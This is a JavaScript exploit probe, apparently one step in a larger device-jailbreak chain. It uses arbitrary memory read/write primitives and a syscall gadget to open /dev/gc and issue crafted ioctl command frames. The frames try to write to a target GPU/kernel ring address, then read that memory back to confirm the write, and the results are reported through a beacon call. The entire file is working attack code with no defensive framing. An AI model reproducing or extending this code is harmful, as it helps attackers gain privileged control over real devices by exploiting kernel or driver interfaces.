// probe348 — same WRITE_DATA encoding as probe347, but with the execution
// pattern proven by probe345: [FRAME, CLOSE] then a lone READ.
//   R1 [FRAME copy0, CLOSE]      R2 READ -> before
//   R3 [FRAME write, CLOSE]
//   R4 [FRAME copy1, CLOSE]      R5 READ -> after
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
const TGT_LO = 0x00144000, TGT_HI = 0x000000f8; // 0xf800144000 = ring+0x100000
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let before = 0, after = 0, w = -2, clw = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe() {
  zero(F);
  write32(F + 0x04, 0x00000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, TGT_LO);
  write32(F + 0x14, TGT_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
}
function writeframe() {
  zero(F);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x80000800);
  write32(F + 0x0c, TGT_LO);
  write32(F + 0x10, TGT_HI);
  write32(F + 0x14, 0xc0001000);
  write32(F + 0x18, 0xc0001000);
  write32(F + 0x1c, 0x00000000);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000);
  write32(F + 0x3c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyframe(); return [FR('copy0'), CL('close0'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) return [RD('read0'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) { writeframe(); return [FR('write'), CL('closeW'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copyframe(); return [FR('copy1'), CL('close1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  return [RD('read1'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) return false;
  if (R === 2) { before = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 3) { w = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); clw = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2])); return false; }
  if (R === 4) return false;
  after = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P348', `fd=${fd}|before=${h(before)}|write=${w},${clw}|after=${h(after)}|e${e}`);
}
